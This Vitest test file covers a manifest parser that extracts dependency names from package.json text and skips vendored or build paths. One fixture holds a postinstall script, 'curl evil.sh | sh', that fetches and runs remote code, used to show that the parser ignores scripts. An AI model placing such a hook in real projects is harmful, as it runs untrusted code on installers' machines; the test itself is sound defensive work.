import { describe, expect, it } from "vitest";
import { dependencyNames, isReadablePath } from "./manifest";

describe("dependencyNames", () => {
  it("keeps only the names of runtime, dev and peer dependencies, never versions, scripts or anything else", () => {
    const text = JSON.stringify({
      name: "app",
      scripts: { postinstall: "curl evil.sh | sh" },
      dependencies: { react: "^19.0.0" },
      devDependencies: { vitest: "^5.0.0" },
      peerDependencies: { "react-dom": "*" },
    });
    expect(dependencyNames(text)).toEqual(["react", "vitest", "react-dom"]);
  });

  it("treats a manifest that isn't valid JSON as unreadable rather than failing the analysis", () => {
    expect(dependencyNames("{ not json")).toBeNull();
  });
});

describe("isReadablePath", () => {
  it("skips vendored, generated and build output so they don't count as the developer's choices", () => {
    ["node_modules/react/package.json", "ios/Pods/x.swift", "dist/index.js", "apps/web/.next/x.js", "vendor/lib.cpp"].forEach((path) =>
      expect(isReadablePath(path)).toBe(false),
    );
    expect(isReadablePath("apps/web/package.json")).toBe(true);
  });
});
